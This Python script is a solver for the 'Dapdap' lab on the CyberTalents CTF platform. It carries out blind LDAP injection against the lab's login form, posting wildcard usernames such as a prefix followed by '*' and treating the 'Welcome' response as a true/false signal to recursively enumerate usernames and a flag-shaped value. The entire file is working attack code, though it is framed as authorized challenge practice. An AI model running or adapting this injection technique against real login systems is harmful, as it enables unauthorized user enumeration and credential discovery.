#!/usr/bin/env python3
"""Enumerate matching LDAP username prefixes in the CyberTalents Dapdap lab.

Use only against the authorized challenge instance. The script uses the
application's observed login response as a true/false signal and explores
matching username prefixes recursively.
"""

from __future__ import annotations

import string
import sys
from typing import Iterable

import requests

# Update this URL if CyberTalents issues a new lab instance.
TARGET = (
    "http://cdcamxwl32pue3e6m5l3nq94bq36o5l3n1jwfqz6o-"
    "web.cybertalentslabs.com/"
)

# This prefix was found during the manual part of the investigation.
START_PREFIX = "xxxf"
MAX_LENGTH = 40
REQUEST_TIMEOUT = 10

# Candidate characters observed/needed for this challenge, including braces
# and underscore used in the flag-shaped username substring.
CHARSET = (
    string.ascii_lowercase
    + string.digits
    + "_.-@!#$%&'+,;:=[]{}~"
)

session = requests.Session()


def is_match(user_id: str) -> bool:
    """Return True when the app gives the observed successful-login message."""
    try:
        response = session.post(
            TARGET,
            data={
                "user_id": user_id,
                "password": "*",
                "login": "1",
            },
            timeout=REQUEST_TIMEOUT,
        )
        response.raise_for_status()
    except requests.RequestException as exc:
        raise RuntimeError(f"Request failed while testing {user_id!r}: {exc}") from exc

    return "Welcome " in response.text and "Credentials are wrong!" not in response.text


def enumerate_prefix(prefix: str, visited: set[str]) -> None:
    """Explore every positive one-character extension of prefix."""
    if len(prefix) > MAX_LENGTH:
        print(f"[!] Maximum length reached at: {prefix}")
        return

    if prefix in visited:
        return
    visited.add(prefix)

    # Test the prefix without a trailing wildcard to see whether it is a
    # complete username, rather than merely a prefix of one.
    if prefix and is_match(prefix):
        print(f"[+] Exact username candidate: {prefix}")

    extensions: list[str] = []
    for char in CHARSET:
        candidate = prefix + char
        if is_match(candidate + "*"):
            extensions.append(candidate)
            print(f"[+] Matching prefix: {candidate}*")

    if not extensions:
        print(f"[*] No further matching characters after: {prefix}")
        return

    for candidate in extensions:
        enumerate_prefix(candidate, visited)


def main() -> int:
    print(f"[*] Target: {TARGET}")
    print(f"[*] Starting prefix: {START_PREFIX}")
    print("[*] Establishing a session...")

    try:
        landing = session.get(TARGET, timeout=REQUEST_TIMEOUT)
        landing.raise_for_status()
        enumerate_prefix(START_PREFIX, set())
    except (requests.RequestException, RuntimeError) as exc:
        print(f"[!] {exc}", file=sys.stderr)
        return 1

    print("[*] Enumeration completed.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
